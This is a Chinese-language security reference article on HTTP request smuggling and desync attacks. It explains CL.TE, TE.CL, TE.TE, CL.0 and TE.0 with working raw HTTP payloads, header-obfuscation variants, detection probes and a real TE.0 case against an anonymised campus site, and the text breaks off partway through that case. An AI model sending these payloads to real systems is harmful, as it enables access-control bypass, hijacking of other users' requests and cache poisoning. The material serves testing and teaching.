---
attack_surface:
  - 协议解析差异
  - 缓存/代理逻辑
impact:
  - 权限提升
  - 身份伪造
  - 信息泄露
  - 完整性破坏
risk_level: 高
---

# HTTP Request Smuggling / HTTP Desync Attack — HTTP 请求走私与异步攻击

> 关联文档：[HTTP Connection Request Smuggling](../HTTP%20Connection%20Request%20Smuggling/README.md) · [HTTP Response Smuggling Desync](../HTTP%20Response%20Smuggling%20Desync/README.md) · [Abusing Hop-by-Hop Headers](../Abusing%20hop-by-hop%20headers/README.md) · [Upgrade Header Smuggling](../Upgrade%20Header%20Smuggling/README.md) · [Cache Poisoning & Cache Deception](../Cache%20Poisoning%26Cache%20Deception/README.md) · [Proxy & WAF Protections Bypass](../Proxy%20%26%20WAF%20Protections%20Bypass/README.md)

---

# 0x01 原理与分类

## 1.0 TL;DR

HTTP 请求走私（HTTP Request Smuggling / HTTP Desync）指前端代理（负载均衡、反向代理）与后端服务器对请求「消息边界」的两个头——`Content-Length`（CL）与 `Transfer-Encoding`（TE）——解释不一致，导致同一个请求在前端被视作一个、在后端被视作两个。攻击链是：攻击者构造同时携带 CL/TE 的歧义请求，前端按一种边界转发，后端按另一种边界切分，多出的字节被后端当作「下一个客户端请求」排队，于是攻击者能篡改紧随其后的真实用户请求（绕过前端鉴权、劫持他人请求、缓存投毒/欺骗、反射型 XSS 等）。本文名词：CL=按十进制字节数计长的 `Content-Length`、TE=按十六进制分块计长的 `Transfer-Encoding: chunked`、desync=两端解析不同步，`CL.TE`/`TE.CL`/`TE.TE` 表示「前端按前者、后端按后者」。扩展变体还包括 `CL.0`/`TE.0`/`0.CL`、`funky chunks`（分块扩展与块行终止符歧义）、HTTP/2 降级（`H2.TE`/`H2.CL`/`H2.0`）、CRLF 驱动的请求拆分与不同步，以及浏览器端（client-side）desync。

## 1.1 攻击面

当**前端代理**与**后端服务器**之间发生**不同步**时，攻击者可以发送一个 **HTTP 请求**，该请求被**前端代理**（负载均衡/反向代理）视为**单个请求**，却被**后端服务器**视为**两个请求**。这使得攻击者能够**修改到达后端服务器的下一个请求**。

**前端**（负载均衡/反向代理）处理 `Content-Length` 或 `Transfer-Encoding` 头，而**后端**服务器处理另一个，导致两个系统之间发生**不同步**。这种不同步非常关键：攻击者发给反向代理的一个请求会被**后端**视为两个不同的请求；危险在于**后端**会把注入的**第二个请求**解释为**来自下一个客户端**，而该客户端的**真实请求**反而成为**注入请求**的一部分。

记住，在 HTTP 中**换行符由 2 个字节（CRLF）组成**，这是理解长度差异的前提：

- **Content-Length**：此头使用**十进制数字**指示请求**主体**的**字节数**；主体预计在最后一个字符结束，**请求末尾不需要换行**。
- **Transfer-Encoding**：此头在**主体**中使用**十六进制数字**指示**下一个块**的**字节数**；**块**必须以**换行**结束，但此换行**不计入**长度指示器。此传输方法必须以**大小为 0 的块后跟 2 个换行**结束：`0`。
- **Connection**：实践中建议在请求走私的第一个请求中使用 `Connection: keep-alive`。

## 1.2 理论基础

**规范依据**：如果收到的消息同时包含 `Transfer-Encoding` 头字段和 `Content-Length` 头字段，则后者必须被忽略（见 [RFC 2616 §4.4](https://www.rfc-editor.org/rfc/rfc2616#section-4.4)）。

**规范演进**：RFC 2616 已被 RFC 9112（HTTP/1.1，经 RFC 7230 系列）取代；HTTP/2 的现行规范为 RFC 9113（见 [链-47](https://www.rfc-editor.org/rfc/rfc9113.html)）。RFC 9113 对 HTTP/2 降级请求的 framing 有更严格约束（见 0x0B）。

**Content-Length**：

1. `Content-Length` 实体头指示发送给接收者的实体主体的大小（以字节为单位）。
2. `Content-Length` 的指示包括不可见字符，即不可见字符也要求被计算字节长度。如 `name=admin\r\n` 的长度为 `12`。

**Transfer-Encoding: chunked**：

1. `Transfer-Encoding` 头指定用于安全传输有效负载主体的编码形式。
2. `Chunked` 意味着大数据以一系列块的形式发送。
3. `chunk-size` 和 `last-chunk` 不纳入 `chunk-data` 的长度计算，`chunk-data` 后面必须接 `CRLF` 表示内容结束。
4. `chunk-size` 计算不包括表示结束的 `CRLF`。

```http
# chunked-body   = *chunk
#             last-chunk
#             trailer-part
#             CRLF

# chunk          = chunk-size [ chunk-ext ] CRLF
#             chunk-data CRLF
# chunk-size     = 1*HEXDIG
# last-chunk     = 1*("0") [ chunk-ext ] CRLF

POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-length: 4
Transfer-Encoding: chunked
Transfer-encoding: cow

5c/r/n                                                👈 chunk-size 分块头：16进制长度 + 可选扩展参数
GPOST / HTTP/1.1/r/n
Content-Type: application/x-www-form-urlencoded/r/n
Content-Length: 15/r/n
/r/n
x=1/r/n                                               👈 分块数据（长度需严格等于声明的字节数）,以 CRLF 结束
0/r/n                                                 👈 终止块（可选头部+空数据）
/r/n                                                  👈 最终结束符
```

> 说明：上述示例中源文档用 `/r/n` 表示 CRLF，实际传输时行结束符应为 `\r\n`（两字节）。

## 1.3 分类依据

HTTP 请求走私通过发送模棱两可的请求来构造，这些请求利用前端和后端服务器在解释 `Content-Length`（**CL**）和 `Transfer-Encoding`（**TE**）头时的差异。主要形式为 **CL.TE**、**TE.CL** 和 **TE.TE**；每种类型代表两端如何优先处理这些头的独特组合，漏洞源于服务器以不同方式处理相同请求，导致意外且潜在恶意的结果。

**TYPE 表**

| 类型 | 请求示例 | 前端代理服务器 | 后端服务器 |
|------|----------|----------------|------------|
| **CL.0** | `GET / HTTP/1.1\r\n`<br>`Host: spidersec.local\r\n`<br>`Content-Length: 44\r\n`<br><br>`GET /test HTTP/1.1\r\n`<br>`Host: spidersec.local\r\n`<br>`\r\n` | ✔️ 检查 Content-Length | ❌ 不检查 Content-Length |
| **TE.0** | `OPTIONS / HTTP/1.1`<br>`Host: {HOST}`<br>`Accept-Encoding: gzip, deflate, br`<br>`Accept: */*`<br>`Accept-Language: en-US;q=0.9,en;q=0.8`<br>`User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.6312.122 Safari/537.36`<br>`Transfer-Encoding: chunked`<br>`Connection: keep-alive`<br><br>`50`<br>`GET <http://our-collaborator-server/> HTTP/1.1`<br>`x: X`<br>`0`<br>`EMPTY_LINE_HERE`<br>`EMPTY_LINE_HERE` | ✔️ 检查 Transfer-Encoding | ❌ 不检查 Transfer-Encoding？具体解释详见 [TE.0 场景](#43-te0) |
| **CL-CL** | `POST / HTTP/1.1\r\n`<br>`Host: spidersec.local\r\n`<br>`Content-Length: 8\r\n`<br>`Content-Length: 7\r\n`<br><br>`12345\r\n`<br>`a` | ✔️ 检查第一个 Content-Length（值为 8） | ❌ 采用第二个 Content-Length（值为 7） |
| **CL-TE** | `POST / HTTP/1.1\r\n`<br>`Host: spidersec.local\r\n`<br>`Connection: keep-alive\r\n`<br>`Content-Length: 6\r\n`<br>`Transfer-Encoding: chunked\r\n`<br>`\r\n`<br>`0\r\n`<br>`\r\n`<br>`G` | ✔️ 优先检查 Content-Length（值为 6）<br>忽略 `Transfer-Encoding` 处理请求头 | ❌ 采用 `Transfer-Encoding: chunked`<br>处理分块数据<br>接受 `Transfer-Encoding` 头部 |
| **TE-CL** | `POST / HTTP/1.1\r\n`<br>`Host: spidersec.local\r\n`<br>`Content-Length: 4\r\n`<br>`Transfer-Encoding: chunked\r\n`<br>`\r\n`<br>`12\r\n`<br>`GPOST / HTTP/1.1\r\n`<br>`\r\n`<br>`0\r\n`<br>`\r\n` | ✔️ 优先检查 `Transfer-Encoding`<br>处理分块数据（值为 12）<br>忽略后续请求注入 | ❌ 采用 `Content-Length: 4`<br>处理后续注入的 `POST` 请求 |
| **TE-TE** | `POST / HTTP/1.1\r\n`<br>`Host: spidersec.local\r\n`<br>`Content-Length: 4\r\n`<br>`Transfer-Encoding: chunked\r\n`<br>`Transfer-encoding: cow\r\n`<br>`\r\n`<br>`5c\r\n`<br>`GPOST / HTTP/1.1\r\n`<br>`Content-Type: application/x-www-form-urlencoded\r\n`<br>`Content-Length: 15\r\n`<br>`\r\n`<br>`x=1\r\n`<br>`0\r\n`<br>`\r\n` | ✔️ 解析第一个 `Transfer-Encoding`（chunked）<br>忽略冗余头部<br>处理分块数据（值为 5c） | ❌ 解析第二个 `Transfer-Encoding`（cow）<br>但是 cow 为非标准编码类型，后端服务器被迫接受 `Content-Length: 4` |

> [!NOTE]
> 在前面的表中，您应该添加 TE.0 技术，类似于 CL.0 技术，但使用 `Transfer-Encoding`。

三类经典类型的结果语义：**CL.TE** 后端把其终止 chunk 之后的字节当作下一个请求的开头；**TE.CL** 后端只消费它信任的长度，把剩余字节留在队列中；**TE.TE** 一端忽略或以不同方式解析混淆的 TE 头，退化为 CL.TE 或 TE.CL 行为。

按「两端各按哪一端处理」可归为六类，各类型详解见后续章节：

- **CL.TE**：前端按 CL、后端按 TE（见 0x03 3.1）。
- **TE.CL**：前端按 TE、后端按 CL（见 0x03 3.2）。
- **TE.TE**：两端都支持 TE，靠混淆让一端忽略 TE（见 0x03 3.3）。
- **CL.CL**：两端都按 CL，通常不走私（见 0x04 4.1）。
- **CL.0**：CL 存在且非零，后端当 0 忽略（见 0x04 4.2）。
- **TE.0**：TE 存在，后端当 0 忽略（见 0x04 4.3）。

**扩展变体与扩展章节**：

- **0.CL**：`Content-Length` 值拆到下一行，前端忽略 CL、后端等待永不到来的 body（见 4.5）。
- **Vert.x 部分头名比较**：`Content-Xength` 被当作 `Content-Length`（见 4.6）。
- **funky chunks**：分块扩展与块行终止符解析歧义（见 4.7）。
- **2026 新兴触发族**：HTTP/1.0 + TE、响应语义混入 / Shared-Parser Confusion、重复同值 CL、CONNECT 隧道混淆（见 4.8）。
- **反向代理解析隐患（Pingora 2026）**：过早 `Upgrade` 透传、`Transfer-Encoding` 规范化缺陷 + HTTP/1.0 close-delimited 回退、仅按路径的缓存键（见 4.9–4.11）。
- **CRLF 驱动的请求拆分与不同步**（见 0x0A）。
- **HTTP/2 降级中的请求走私**（见 0x0B）。
- **浏览器端请求走私（client-side desync）**（见 0x0C）。

---

# 0x02 检测 / 前置条件

识别 HTTP 请求走私漏洞通常可以通过时间技术实现，这依赖于观察服务器响应被操纵请求所需的时间。这些技术对于检测 CL.TE 和 TE.CL 漏洞特别有用。除了这些方法，还有其他策略和工具可以用来查找此类漏洞。

## 2.1 前置条件与测试准备

> [!TIP]
> 在尝试使用 Burp Suite 进行利用时，**禁用 `Update Content-Length` 和 `Normalize HTTP/1 line endings`**，因为某些工具会滥用换行符、回车和格式错误的内容长度。同时，记得使用 `HTTP/1.1`。

走私的第一个请求建议使用 `Connection: keep-alive`，以维持连接、让被走私的字节留在连接中供后端当作下一个请求读取。

## 2.2 基于响应时间发现 CL.TE

- **方法**：发送一个 CL.TE 探针（`Content-Length: 4` + `Transfer-Encoding: chunked`）。如果应用程序存在漏洞，将导致后端服务器等待额外数据。

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Transfer-Encoding: chunked
Connection: keep-alive
Content-Length: 4

1
A
0
```

- **观察**：前端服务器根据 `Content-Length` 处理请求并提前截断消息；后端服务器期望接收分块消息，等待下一个从未到达的块，导致延迟。
- **指标**：响应超时或长时间延迟；从后端服务器收到 400 Bad Request 错误，有时附带详细的服务器信息。

## 2.3 基于响应时间发现 TE.CL

- **方法**：发送一个请求，如果应用程序存在漏洞，将导致后端服务器等待额外数据。

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Transfer-Encoding: chunked
Connection: keep-alive
Content-Length: 6

0
X
```

- **观察**：前端服务器根据 `Transfer-Encoding` 处理请求并转发整个消息；后端服务器期望根据 `Content-Length` 接收消息，等待从未到达的额外数据，导致延迟。
- **指标**：响应超时或长时间延迟；从后端服务器收到 400 Bad Request 错误，有时附带详细的服务器信息。

> 说明：示例 body 的可见行为 `0` 与 `X`（逐行发送为 `0\r\nX`，共 4 字节；若 `X` 行以 CRLF 结束则为 6 字节，正好等于 `Content-Length: 6`）。标准 TE.CL 时间探针写作 `0\r\n\r\nX`（6 字节）：前端按 chunked 在 `0\r\n\r\n`（5 字节）处结束请求，后端按 `Content-Length` 等待第 6 字节而延迟。判读时以「前端按 TE、后端按 CL 等待剩余字节」为准。

## 2.4 其他发现方法

- **差异响应分析**：发送略有不同版本的请求，观察服务器响应是否以意外方式不同，指示解析差异。
- **使用自动化工具**：像 Burp Suite 的 **HTTP Request Smuggler** 扩展（见 [HTTP Request Smuggler](https://github.com/PortSwigger/http-request-smuggler)）可以通过发送各种模糊请求并分析响应，自动测试这些漏洞。
- **Content-Length 变异测试**：发送具有不同 `Content-Length` 值、且与实际内容长度不一致的请求，观察服务器如何处理此类不匹配。
- **Transfer-Encoding 变异测试**：发送具有模糊或格式错误的 `Transfer-Encoding` 头的请求，并监控前端和后端服务器对这种操控的不同响应。

## 2.5 漏洞确认与测试注意事项

在确认时间技术有效后，验证客户端请求是否可以被操控至关重要。一种简单的方法是尝试毒化请求，例如使对 `/` 的请求返回 404 响应；可利用 [CL.TE / TE.CL 变体](#31-clte) 中的示例来毒化客户端请求以引发 404 响应。

**关键考虑事项**（在通过干扰其他请求测试请求走私漏洞时）：

- **独立的网络连接**：「攻击」和「正常」请求应通过独立的网络连接发送。对两个请求使用相同的连接并不能验证漏洞的存在。
- **一致的 URL 和参数**：力求对两个请求使用相同的 URL 和参数名称。现代应用程序通常根据 URL 和参数将请求路由到特定的后端服务器；匹配这些可以增加两个请求由同一服务器处理的可能性，这是成功攻击的前提。
- **时间和竞争条件**：「正常」请求旨在检测「攻击」请求的干扰，与其他并发应用请求竞争。因此，在「攻击」请求后立即发送「正常」请求；繁忙的应用程序可能需要多次尝试才能确认漏洞。
- **负载均衡挑战**：作为负载均衡器的前端服务器可能将请求分配到不同的后端系统。如果「攻击」和「正常」请求落在不同的系统上，攻击将不会成功；这可能需要多次尝试才能确认。
- **意外用户影响**：如果攻击无意中影响了另一个用户（不是您发送的「正常」请求），说明它影响了其他应用用户。持续测试会干扰他人，需要谨慎处理。

## 2.6 Visible-Hidden 解析差异模型

HTTP/1.1 通常在同一个持久 TCP 连接上承载多个请求。系统之间对同一连接的解析差异，可以让一个已发送的请求在最终后端或中间层看来变成两个或更多请求。

PortSwigger 的 HTTP/1 Must Die 研究提出了检测 WAF 可能漏掉的 desync 行为的思路：visible-versus-hidden 模型寻找「差分解析造成的响应差异」，而不立即触发跨用户影响 [链-02](https://portswigger.net/research/http1-must-die)。

例如，把正常的 `Host` 头与带前导空格的 ` host` 头作对比。如果后端拒绝后一个值、前端忽略这个畸形头，两种解释之间的差异就是很强的 desync 信号：

- **Hidden-Visible（H-V）**：某个头对前端隐藏、对后端可见，后端据此产生与前端预期不同的响应。
- **Visible-Hidden（V-H）**：被遮蔽的头对前端可见、对后端隐藏，后端因此看不到前端已处理的那个头。

该技术曾在 AWS ALB 与 IIS 之间暴露差异：`Host: foo/bar` 返回 `400, Server: awselb/2.0`，而 `Host : foo/bar` 返回 `400, Server: Microsoft-HTTPAPI/2.0`，说明后者到达了后端，属于 hidden-visible（H-V）情形。

AWS 侧的行为没有修正，但可以通过设置 `routing.http.drop_invalid_header_fields.enabled` 与 `routing.http.desync_mitigation_mode = strictest` 缓解 [链-02](https://portswigger.net/research/http1-must-die)。

## 2.7 `Expect: 100-continue` 探测

`Expect: 100-continue` 可在请求走私 / desync 探测中用作辅助：例如在 CRLF 驱动的盲请求隧道场景里，注入 `Expect: 100-continue` 有时会让前端转发意外的 `100 Continue` 与隧道响应（见 10.3）。该请求头的完整行为见 [Special HTTP Headers](../../Web%20Servers%20%26%20Middleware/Special%20HTTP%20Headers/README.md)。

## 2.8 通用跨请求污染检测与 clean/dirty 探针

时间探针对 CL.TE / TE.CL 死锁仍然有用，但较新的工具会直接寻找可复现的**跨请求污染**，而不是先猜 desync 类别。先记录一个稳定的 **control/victim** 请求及其正常响应，在**另一条独立连接**上发送候选触发请求，然后立即重复同一个 victim 请求。如果 victim 响应可复现地变化，说明请求隔离已被打破——即使还不知道根因是 CL.0、TE.0、响应队列投毒还是别的类别 [链-36](https://portswigger.net/research/can-ai-do-novel-security-research)。

一个很好的分类技巧是：在疑似 body 里放一个**可识别的请求**，寻找独特的后端响应。例如 `GET / HTTP/777` 应当触发 `505 HTTP Version Not Supported`，而被走私的 `TRACE` 请求可以把转义后的字节反射回响应里。这样无需预先写死解析差异即可发现未知的 desync 类别 [链-36](https://portswigger.net/research/can-ai-do-novel-security-research)。

**Clean probes vs dirty probes**：

- 不要把「返回了两个响应」本身当作证明。如果触发请求足够歧义，目标完全可以把它合法地解析成**两个流水线请求**，那你可能只观察到了正常的 HTTP/1.1 行为。
- 优先使用 **clean probes**：RFC 合规、只有一个无歧义 body 边界的请求。如果 clean 请求仍导致第二个响应，或改变了后续 victim 的响应，那才是强得多的 desync 信号 [链-36](https://portswigger.net/research/can-ai-do-novel-security-research)。

## 2.9 Protocol-ruler 变换检测

如果后端有明确的**最大头长度**上限，可以把这个上限当作黑盒标尺，在没有头被反射时也能检测前端重写。先测出最大可接受的 header 值长度，把其中几个已知字节替换为候选字节序列，再测一次。如果两个字节就让接受边界收缩约 10 字节，说明前端很可能在转发前把这几个字节展开或规范化了。该方法可用于发现 Unicode/mojibake 重写、头丢弃/覆盖，以及随后会造成前后端解析分歧的伪造头规范化 [链-36](https://portswigger.net/research/can-ai-do-novel-security-research)。

```http
GET / HTTP/1.1
Host: target
A: AAA...{64040}    -> 200

GET / HTTP/1.1
Host: target
A: AAA...{64041}    -> 400
```

```http
GET / HTTP/1.1
Host: target
A: <candidate-bytes>AAA...{64030}    -> 200
```

> [!TIP]
> 如果想自动化触发生成、排列和验证，而不只是手动探测，可参考 AI-Assisted Fuzzing & Automated Vulnerability Discovery（待建）中 HTTP Terminator 背后的通用 LLM / evaluator 模式 [链-36](https://portswigger.net/research/can-ai-do-novel-security-research)。

## 2.10 流水线伪影与真实请求走私的判别

连接复用（keep-alive）和 HTTP/1.1 流水线很容易在「同一 socket 连发多个请求」的测试工具里制造「走私」假象。需要把无害的客户端伪影与服务端真正的 desync 区分开 [链-28](https://portswigger.net/research/how-to-distinguish-http-pipelining-from-request-smuggling)[链-29](https://http1mustdie.com/)。

### 2.10.1 为什么流水线会造成经典假阳性

HTTP/1.1 复用单条 TCP/TLS 连接，并在同一流上拼接请求与响应。流水线模式下客户端背靠背发送多个请求，依赖按序返回响应。一个常见的假阳性是在单条连接上把畸形的 CL.0 风格 payload 连发两次：

```http
POST / HTTP/1.1
Host: hackxor.net
Content_Length: 47

GET /robots.txt HTTP/1.1
X: Y
```

响应可能看起来像：

```http
HTTP/1.1 200 OK
Content-Type: text/html

```

```http
HTTP/1.1 200 OK
Content-Type: text/plain

User-agent: *
Disallow: /settings
```

如果服务器忽略了畸形的 `Content_Length`，就不存在前后端 desync。在连接复用的前提下，客户端实际发出的是下面这样的字节流，服务器将其解析为两个独立请求：

```http
POST / HTTP/1.1
Host: hackxor.net
Content_Length: 47

GET /robots.txt HTTP/1.1
X: YPOST / HTTP/1.1
Host: hackxor.net
Content_Length: 47

GET /robots.txt HTTP/1.1
X: Y
```

影响：无。只是客户端与服务端的 framing 不同步了。

> [!TIP]
> 依赖复用 / 流水线的 Burp 模块包括：Turbo Intruder（`requestsPerConnection>1`）、Intruder 的「HTTP/1 connection reuse」、Repeater 的「Send group in sequence (single connection)」或「Enable connection reuse」。

### 2.10.2 判别测试：流水线还是真 desync（litmus tests）

1. **关闭复用重测**：在 Burp Intruder/Repeater 中关闭 HTTP/1 复用，避免「Send group in sequence」；在 Turbo Intruder 中设置 `requestsPerConnection=1`、`pipeline=False`。如果行为消失，多半是客户端流水线——除非目标是 connection-locked / stateful，或属于客户端 desync。
2. **HTTP/2 嵌套响应检查**：发送一个 HTTP/2 请求，如果响应体里包含完整的嵌套 HTTP/1 响应，就证明是后端解析 / desync 缺陷，而不是纯粹的客户端伪影。
3. **面向 connection-locked 前端的 partial-requests 探测**：有些前端只有在客户端复用连接时才复用上游后端连接。用 partial-requests 检测前端是否镜像了客户端复用行为；参考 PortSwigger「Browser‑Powered Desync Attacks」中的 connection-locked 技术 [链-30](https://portswigger.net/research/browser-powered-desync-attacks)。
4. **状态探针**：观察同一 TCP 连接上首个请求与后续请求的差异（first-request routing / validation）。Burp「HTTP Request Smuggler」内置 connection-state probe 可自动化这一步。
5. **观察线路字节**：使用 Burp「HTTP Hacker」扩展，在测试复用与 partial request 时直接查看拼接与消息 framing。

## 2.11 连接锁定请求走私（reuse-required）

有些前端只有在客户端复用连接时才会复用上游连接。此时走私确实存在，但以客户端复用为条件。要区分并证明影响：

- **证明服务端缺陷**：
  - 使用 HTTP/2 嵌套响应检查；或
  - 用 partial-requests 证明前端只在客户端复用时复用上游。
- **即使直接跨用户 socket 滥用被阻断，也要证明真实影响**：
  - 缓存投毒：通过 desync 投毒共享缓存，让响应影响其他用户。
  - 内部头泄露：反射前端注入的头（如认证/信任头），并转向认证绕过。
  - 绕过前端控制：把受限路径/方法走私过前端。
  - Host 头滥用：结合 host 路由怪癖转向内部虚拟主机。
- **操作流程**：
  - 用可控复用复现（Turbo Intruder `requestsPerConnection=2`，或 Burp Repeater tab group →「Send group in sequence (single connection)」）。
  - 再串联缓存投毒 / 头泄露 / 控制绕过原语，展示跨用户或授权影响。

另见连接状态攻击（密切相关但不属于严格意义上的走私）：[HTTP Connection Request Smuggling](../HTTP%20Connection%20Request%20Smuggling/README.md)。

## 2.12 辅助判别工具

- **HTTP Hacker**（Burp BApp Store）：暴露底层 HTTP 行为与 socket 拼接过程。
- **“Smuggling or pipelining?” Burp Repeater Custom Action**：[链-10](https://github.com/PortSwigger/bambdas/blob/main/CustomAction/SmugglingOrPipelining.bambda)。
- **Turbo Intruder**：通过 `requestsPerConnection` 精确控制连接复用。
- **Burp HTTP Request Smuggler**：内置 connection-state probe，用于发现 first-request routing / validation。

> [!NOTE]
> 除非能证明服务端 desync 并给出具体影响（被投毒的缓存产物、泄露内部头从而绕过权限、绕过前端控制等），否则把仅由复用产生的效应视为非问题。

---

# 0x03 基础变体：CL.TE / TE.CL / TE.TE

## 3.1 CL.TE

- **前端（CL）**：根据 `Content-Length` 头处理请求。
- **后端（TE）**：根据 `Transfer-Encoding` 头处理请求。
- **攻击场景**：
  - 攻击者构造一个**同时包含 `Content-Length` 和 `Transfer-Encoding: chunked` 的请求**，且：
    1. 请求体包含**合法的分块终止符**（`0\r\n\r\n`），用于欺骗后端结束当前请求。
    2. `Content-Length` 的值设置为**分块终止符字节数 + 走私数据的字节数**，迫使前端读取并转发全部数据。
  - 前端根据 `Content-Length` 读取完整的请求体（包括分块终止符后的走私数据），并将其转发至后端。
  - 后端解析到分块终止符后，认为当前请求已结束，剩余的走私数据滞留缓冲区，**被当作下一个独立请求处理**。
- **示例**：

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 30                <!-- 分块终止符5字节 + 走私数据25字节 -->
Connection: keep-alive
Transfer-Encoding: chunked

0
                                  <!-- 分块终止符（5字节） -->
GET /404 HTTP/1.1
Foo: x                            <!-- 走私数据（25字节） -->
```

## 3.2 TE.CL

- **前端（TE）**：根据 `Transfer-Encoding` 头处理请求。
- **后端（CL）**：根据 `Content-Length` 头处理请求。
- **攻击场景**：
  - 攻击者发送一个分块请求，其中块大小（`7b`，十六进制即 123 字节）和实际内容长度（`Content-Length: 4`）不一致，该**实际长度**是指后端接收到的内容长度。
  - 前端服务器遵循 `Transfer-Encoding`，将整个请求转发给后端。
  - 后端服务器遵循 `Content-Length`，仅处理请求的初始部分（`7b\r\n`），将其余部分视为后续请求的一部分。
- **示例**：

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 4
Connection: keep-alive
Transfer-Encoding: chunked

7b
GET /404 HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 30

x=
0

```

## 3.3 TE.TE

- **服务器**：两者都支持 `Transfer-Encoding`，但其中一个可以通过混淆被欺骗以忽略它。
- **攻击场景**：
  - 攻击者发送一个带有混淆 `Transfer-Encoding` 头的请求。
  - 根据哪个服务器（前端或后端）未能识别混淆，可能会利用 CL.TE 或 TE.CL 漏洞。即混淆头导致前端或后端处理出现问题，使其被迫接受 CL 对数据长度的指示。
  - 请求中未被一端处理的部分，成为后续请求的一部分，导致走私。
- **示例**：

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-length: 4
Transfer-Encoding: chunked
Transfer-encoding: cow

5c
GPOST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1
0
```

- **混淆 Payload**：

```http
Transfer-Encoding: xchunked
Transfer-Encoding : chunked
Transfer-Encoding: chunked
Transfer-Encoding: x
Transfer-Encoding:[tab]chunked
[space]Transfer-Encoding: chunked
X: X[\n]Transfer-Encoding: chunked
Transfer-Encoding
: chunked
```

> 说明：上述每种混淆变体使哪一端忽略 `Transfer-Encoding`，决定了它退化为 CL.TE 还是 TE.CL；具体适用端取决于被测组件，应以实测为准。

上述变体中重复出现的 `Transfer-Encoding: chunked` 与 `Transfer-Encoding: x` 对应「重复 Transfer-Encoding 头」变体（不同实现可能只取第一个或最后一个头）。

---

# 0x04 边界与异常变体：CL.CL / CL.0 / TE.0

## 4.1 CL.CL

- 两个服务器仅根据 `Content-Length` 头处理请求。
- 前端选择其中一个 CL 进行处理，而后端使用另一个。
- 这种情况通常不会导致走私，因为两个服务器在解释请求长度时是一致的。
- **示例**：

```http
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 10
Content-Length: 7
Connection: keep-alive

aaaaa
bbb
```

## 4.2 CL.0

- 指 `Content-Length` 头存在且值不为零，表示请求主体有内容；但后端忽略 `Content-Length` 头（视为 0），而前端解析它。
- 这在理解和构造走私攻击中至关重要，因为它影响服务器确定请求结束的方式。
- **示例**：

```http
POST /resources/images/blog.svg HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Cookie: session=YOUR-SESSION-COOKIE
Connection: keep-alive
Content-Length: 50

GET /admin/delete?username=carlos HTTP/1.1
Foo: x

```

## 4.3 TE.0

- 类似于 CL.0，但使用 TE：指 `Transfer-Encoding` 头存在且为 `chunked`，表示请求主体有内容。
- 关于 TE.0 起作用的猜测 [James Kettle 关于 TE.0 的 LinkedIn 帖](https://www.linkedin.com/posts/james-kettle-albinowax_unveiling-te0-http-request-smuggling-discovering-activity-7219606594211192832-rT6-)（需登录）：
  - **猜测一**：后端忽略 `Content-Length` 头，前端转发时删除了 POST 数据的第一行，或后端忽略了 POST 数据的第一行，如示例中的 `chunk-size` 行。
  - **猜测二**：前端服务器正在重写分块消息体以通过 `Content-Length` 传输，但忘记设置 `Content-Length` 标头。此过程会删除 `chunk-size` 和 `last-chunk` 部分，只保留 `chunk-data` 部分，此种可能性更大。
- 技术在此报告 [Bugcrowd：Unveiling TE.0 HTTP Request Smuggling](https://www.bugcrowd.com/blog/unveiling-te-0-http-request-smuggling-discovering-a-critical-vulnerability-in-thousands-of-google-cloud-websites/)：报告中提到在 TE.0 攻击中 `GET` 和 `POST` 都失败了，只有 `OPTIONS` 生效，出问题的云商都是 Google，因此猜测二提及的行为估计与 Google 针对特定请求方法的行为有关。
- **示例**：

```http
OPTIONS / HTTP/1.1
Host: {HOST}
Accept-Encoding: gzip, deflate, br
Accept: */*
Accept-Language: en-US;q=0.9,en;q=0.8
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.6312.122 Safari/537.36
Transfer-Encoding: chunked
Connection: keep-alive

50                                                 👈 chunk-size
GET <http://our-collaborator-server/> HTTP/1.1
x: X                                               👈 chunk-data
0
EMPTY_LINE_HERE                                    👈 last-chunk
EMPTY_LINE_HERE
```

> 说明：本节 TE.0 的成因目前只有上述两种「猜测」，尚无统一机制结论；4.4 给出一个真实案例。

## 4.4 真实 TE.0 案例：学院智慧校园系统

某学院智慧校园系统存在 **请求走私漏洞（TE.0）**。当请求头包含 `Transfer-Encoding: chunked`，某个中间设备会重写请求（是由 `XContent-Type: multipart/form-data` 诱发了重写行为？），关于重写规则有以下两种猜想：

1. 重写请求，将 `TE` 重写为 `CL`，并且将 `CL` 设置为 0。
2. 重写请求，将 `TE` 重写为 `CL`，没有添加 `CL` 头。

基于以下测试情况，更倾向于第一种猜想。因为在 **请求走私-1** 中，已经存在 `CL` 头，所谓「没有添加 `CL` 头」并不那么经得起推敲：

- 请求走私-1

```http
POST /signup/request/component HTTP/1.1
Host: xx.xx.cn
Accept: */*
X-Requested-With: XMLHttpRequest
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090c11)XWEB/11581
Content-Type: application/x-www-form-urlencoded
XContent-Type: multipart/form-data
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Connection: keep-alive
Transfer-Encoding: chunked
Content-Length: 798

312
POST /signup/request/component HTTP/1.1
Host: xx.xx.cn
Accept: */*
X-Requested-With: XMLHttpRequest
Content-Type: application/x-www-form-urlencoded
XContent-Type: multipart/form-data
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.9
Connection: keep-alive
Content-Length: 500

